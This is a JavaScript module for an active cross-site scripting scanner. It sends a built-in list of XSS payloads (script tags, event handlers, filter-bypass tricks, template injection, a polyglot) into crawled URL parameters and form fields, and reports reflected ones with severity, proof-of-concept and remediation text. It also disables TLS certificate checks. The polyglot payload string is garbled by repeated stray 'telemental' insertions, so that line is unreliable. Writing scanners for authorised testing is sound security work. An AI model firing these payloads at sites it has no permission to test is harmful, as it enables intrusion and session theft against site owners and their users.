/**
 * Active XSS Tester — Injects XSS payloads into discovered forms and
 * URL parameters, then checks if they are reflected in the response.
 */

const axios = require('axios');
const https = require('https');
const { URL } = require('url');

class XSSTester {
  constructor(options = {}) {
    this.timeout = options.timeout || 10000;
    this.userAgent = options.userAgent || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36';
    this.maxTests = options.maxTests || 500;
    this.testCount = 0;

    // XSS payload library — from basic to advanced
    this.payloads = [
      // Reflection detection probes
      { payload: '<xss_probe_7a3f>', type: 'reflection', desc: 'HTML tag reflection probe' },
      { payload: '"><xss_probe_7a3f>', type: 'reflection', desc: 'Attribute breakout probe' },
      { payload: "'-xss_probe_7a3f-'", type: 'reflection', desc: 'JS string breakout probe' },

      // Standard XSS
      { payload: '<script>alert("XSS")</script>', type: 'stored/reflected', desc: 'Basic script injection' },
      { payload: '"><script>alert("XSS")</script>', type: 'reflected', desc: 'Attribute breakout + script' },
      { payload: "'-alert('XSS')-'", type: 'reflected', desc: 'JS context injection' },
      { payload: '<img src=x onerror=alert("XSS")>', type: 'reflected', desc: 'IMG tag event handler' },
      { payload: '<svg onload=alert("XSS")>', type: 'reflected', desc: 'SVG onload' },
      { payload: '<body onload=alert("XSS")>', type: 'reflected', desc: 'Body onload' },
      { payload: '"><img src=x onerror=alert("XSS")>', type: 'reflected', desc: 'Attribute breakout + IMG' },

      // Filter bypass payloads
      { payload: '<scr<script>ipt>alert("XSS")</scr</script>ipt>', type: 'bypass', desc: 'Nested tag bypass' },
      { payload: '<ScRiPt>alert("XSS")</ScRiPt>', type: 'bypass', desc: 'Mixed case bypass' },
      { payload: '<img src="x" onerror="alert(&#39;XSS&#39;)">', type: 'bypass', desc: 'HTML entity bypass' },
      { payload: '"><iframe src="javascript:alert(\'XSS\')">', type: 'bypass', desc: 'Iframe javascript: URI' },
      { payload: '<details open ontoggle=alert("XSS")>', type: 'bypass', desc: 'Details ontoggle' },
      { payload: '<marquee onstart=alert("XSS")>', type: 'bypass', desc: 'Marquee onstart' },
      { payload: '<input onfocus=alert("XSS") autofocus>', type: 'bypass', desc: 'Input autofocus' },
      { payload: '<select onfocus=alert("XSS") autofocus>', type: 'bypass', desc: 'Select autofocus' },
      { payload: '<textarea onfocus=alert("XSS") autofocus>', type: 'bypass', desc: 'Textarea autofocus' },
      { payload: "javascript:alert('XSS')", type: 'href', desc: 'JavaScript URI' },

      // DOM-based XSS triggers
      { payload: '#<img src=x onerror=alert("XSS")>', type: 'dom', desc: 'DOM hash injection' },
      { payload: '{{constructor.constructor("alert(1)")()}}', type: 'template', desc: 'Template injection (Angular/Vue)' },
      { payload: '${alert("XSS")}', type: 'template', desc: 'Template literal injection' },

      // Polyglot XSS (works in multiple contexts)
      { payload: "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%%0telemental0telemental%0Aon\\telemental0telemental%0d//telemental0telemental</stYle/</telemental0telemental/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e", type: 'polyglot', desc: 'Multi-context polyglot' },
    ];

    this.axiosInstance = axios.create({
      timeout: this.timeout,
      maxRedirects: 3,
      validateStatus: () => true,
      headers: { 'User-Agent': this.userAgent },
      httpsAgent: new https.Agent({ rejectUnauthorized: false })
    });
  }

  /**
   * Test all discovered forms and parameters for XSS
   */
  async test(crawlResults, onProgress) {
    const findings = [];
    this.testCount = 0;

    // Test URL parameters (reflected XSS via GET)
    if (onProgress) onProgress(`Testing ${crawlResults.parameters?.length || 0} URL parameters for reflected XSS...`);
    const paramFindings = await this._testUrlParams(crawlResults, onProgress);
    findings.push(...paramFindings);

    // Test forms (reflected/stored XSS via POST/GET)
    if (onProgress) onProgress(`Testing ${crawlResults.forms?.length || 0} forms for XSS...`);
    const formFindings = await this._testForms(crawlResults, onProgress);
    findings.push(...formFindings);

    if (onProgress) onProgress(`XSS testing complete: ${findings.length} potential XSS found (${this.testCount} tests run)`);

    return findings;
  }

  /** Test URL parameters for reflected XSS */
  async _testUrlParams(crawlResults, onProgress) {
    const findings = [];
    const pages = crawlResults.pages || [];

    // Collect pages with URL parameters
    const pagesWithParams = pages.filter(p => {
      try { return new URL(p.url).searchParams.toString().length > 0; } catch (e) { return false; }
    });

    // Also test parameters we discovered on standard pages
    const testUrls = new Set();
    for (const page of pages.slice(0, 20)) {
      for (const param of (crawlResults.parameters || []).slice(0, 15)) {
        testUrls.add({ baseUrl: page.url, param });
      }
    }
    for (const page of pagesWithParams) {
      try {
        const parsed = new URL(page.url);
        for (const [param] of parsed.searchParams) {
          testUrls.add({ baseUrl: page.url, param });
        }
      } catch (e) {}
    }

    for (const { baseUrl, param } of [...testUrls].slice(0, 30)) {
      if (this.testCount >= this.maxTests) break;

      // Use a smaller payload set for URL params
      for (const xss of this.payloads.slice(0, 8)) {
        if (this.testCount >= this.maxTests) break;

        try {
          const testUrl = new URL(baseUrl);
          testUrl.searchParams.set(param, xss.payload);

          this.testCount++;
          const response = await this.axiosInstance.get(testUrl.toString());
          const body = typeof response.data === 'string' ? response.data : '';

          // Check if payload is reflected
          if (body.includes(xss.payload)) {
            const isInScript = this._isInScriptContext(body, xss.payload);
            const isInAttribute = this._isInAttributeContext(body, xss.payload);

            findings.push({
              title: `Reflected XSS via URL Parameter "${param}"`,
              severity: isInScript ? 'critical' : 'high',
              category: 'Cross-Site Scripting (XSS)',
              cwe: 'CWE-79',
              type: 'reflected_xss',
              location: testUrl.toString(),
              description: `XSS payload is reflected in the response when injected into the "${param}" URL parameter. Payload type: ${xss.desc}. ${isInScript ? 'Payload appears inside a <script> tag — likely executable.' : ''} ${isInAttribute ? 'Payload appears inside an HTML attribute context.' : ''}`,
              impact: 'An attacker can execute arbitrary JavaScript in a victim\'s browser by sending them a crafted URL, allowing session hijacking, credential theft, and account takeover.',
              proof_of_concept: `GET ${testUrl.toString()}\n\nThe payload "${xss.payload}" was reflected in the HTTP response body.${isInScript ? '\n⚠️ The payload landed inside a <script> context — CONFIRMED EXECUTABLE XSS.' : ''}`,
              remediation: `Sanitize and encode the "${param}" parameter before reflecting it in HTML output. Use a library like DOMPurify for HTML context, or encodeURIComponent for URL context. Implement Content-Security-Policy header.`,
              confidence: isInScript ? 'high' : 'medium',
              detected_by: ['xss-tester']
            });

            // Don't test more payloads for same param if we already found reflection
            break;
          }
        } catch (e) { /* skip */ }
      }
    }

    return findings;
  }

  /** Test forms for XSS */
  async _testForms(crawlResults, onProgress) {
    const findings = [];
    const forms = crawlResults.forms || [];

    for (const form of forms.slice(0, 20)) {
      if (this.testCount >= this.maxTests) break;

      for (const input of form.inputs) {
        if (this.testCount >= this.maxTests) break;
        // Skip hidden, submit, password, file inputs
        if (['hidden', 'submit', 'button', 'file', 'image', 'password'].includes(input.type)) continue;

        for (const xss of this.payloads.slice(0, 6)) {
          if (this.testCount >= this.maxTests) break;

          try {
            this.testCount++;
            const formData = {};

            // Fill form with normal values, inject payload into target field
            for (const field of form.inputs) {
              if (field.name === input.name) {
                formData[field.name] = xss.payload;
              } else {
                formData[field.name] = field.value || this._getDefaultValue(field.type);
              }
            }

            let response;
            if (form.method === 'POST') {
              response = await this.axiosInstance.post(form.action, new URLSearchParams(formData).toString(), {
                headers: { 'Content-Type': 'application/x-www-form-urlencoded' }
              });
            } else {
              const testUrl = new URL(form.action);
              Object.entries(formData).forEach(([k, v]) => testUrl.searchParams.set(k, v));
              response = await this.axiosInstance.get(testUrl.toString());
            }

            const body = typeof response.data === 'string' ? response.data : '';

            if (body.includes(xss.payload)) {
              const isInScript = this._isInScriptContext(body, xss.payload);

              findings.push({
                title: `XSS via Form Input "${input.name}" (${form.method})`,
                severity: isInScript ? 'critical' : 'high',
                category: 'Cross-Site Scripting (XSS)',
                cwe: 'CWE-79',
                type: form.method === 'POST' ? 'stored_xss_candidate' : 'reflected_xss',
                location: `Form: ${form.action} | Field: ${input.name}`,
                description: `XSS payload is reflected when submitted via the "${input.name}" field in a ${form.method} form at ${form.page}. Payload: ${xss.desc}. ${form.method === 'POST' ? '⚠️ This is a POST form — could be STORED XSS if data is persisted.' : ''}`,
                impact: form.method === 'POST'
                  ? 'If the injected data is stored and displayed to other users, this is a STORED XSS vulnerability — the most severe form. Any user viewing the page would have malicious JavaScript executed in their browser.'
                  : 'An attacker can craft a malicious form submission link to execute JavaScript in a victim\'s browser context.',
                proof_of_concept: `${form.method} ${form.action}\nContent-Type: application/x-www-form-urlencoded\n\n${Object.entries(formData).map(([k, v]) => `${k}=${encodeURIComponent(v)}`).join('&')}\n\nPayload "${xss.payload}" was reflected in the response.`,
                remediation: `Encode all user input before rendering in HTML. Use context-appropriate encoding (HTML entities for HTML context, JS escaping for script context). Implement CSP headers.`,
                confidence: isInScript ? 'high' : 'medium',
                detected_by: ['xss-tester']
              });
              break;
            }
          } catch (e) { /* skip */ }
        }
      }
    }

    return findings;
  }

  /** Check if payload is inside a <script> tag */
  _isInScriptContext(html, payload) {
    const idx = html.indexOf(payload);
    if (idx === -1) return false;
    const before = html.substring(Math.max(0, idx - 500), idx).toLowerCase();
    const lastScriptOpen = before.lastIndexOf('<script');
    const lastScriptClose = before.lastIndexOf('</script');
    return lastScriptOpen > lastScriptClose;
  }

  /** Check if payload is inside an HTML attribute */
  _isInAttributeContext(html, payload) {
    const idx = html.indexOf(payload);
    if (idx === -1) return false;
    const before = html.substring(Math.max(0, idx - 200), idx);
    const quoteCount = (before.match(/"/g) || []).length;
    return quoteCount % 2 === 1; // Inside a quoted attribute
  }

  /** Get default value for a form field type */
  _getDefaultValue(type) {
    switch (type) {
      case 'email': return 'test@example.com';
      case 'number': return '1';
      case 'tel': return '1234567890';
      case 'url': return 'https://example.com';
      case 'date': return '2024-01-01';
      default: return 'test';
    }
  }
}

module.exports = XSSTester;
